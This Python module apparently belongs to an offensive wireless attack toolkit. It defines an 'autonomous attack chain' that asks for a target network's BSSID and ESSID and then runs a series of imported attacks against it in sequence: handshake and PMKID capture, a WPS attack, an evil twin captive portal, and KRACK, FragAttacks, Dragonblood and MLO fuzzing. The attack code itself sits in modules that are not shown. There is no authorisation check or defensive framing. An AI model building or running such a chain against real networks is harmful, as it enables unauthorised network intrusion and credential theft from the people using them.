import time
from .handshake import capture_handshake
from .pmkid import capture_pmkid
from .wps import wps_attack
from .evil_twin import evil_twin_portal
from .krack import krack_test
from .fragattack import fragattack_test
from .dragonblood import dragonblood_test
from .mlo_fuzzing import mlo_fuzz

class AttackChain:
    def __init__(self, cfg):
        self.cfg = cfg

    def launch(self):
        print("[*] Launching autonomous attack chain...")
        target_bssid = input("Enter target BSSID: ")
        target_essid = input("Enter target ESSID: ")

        # Sequence: handshake capture, PMKID, evil twin, then modern tests
        capture_handshake(self.cfg, target_bssid, target_essid)
        capture_pmkid(self.cfg, target_bssid)
        wps_attack(self.cfg, target_bssid)
        evil_twin_portal(self.cfg, target_essid)
        krack_test(self.cfg, target_bssid)
        fragattack_test(self.cfg, target_bssid)
        dragonblood_test(self.cfg, target_bssid)
        mlo_fuzz(self.cfg, target_bssid)
        print("[+] Chain complete.")
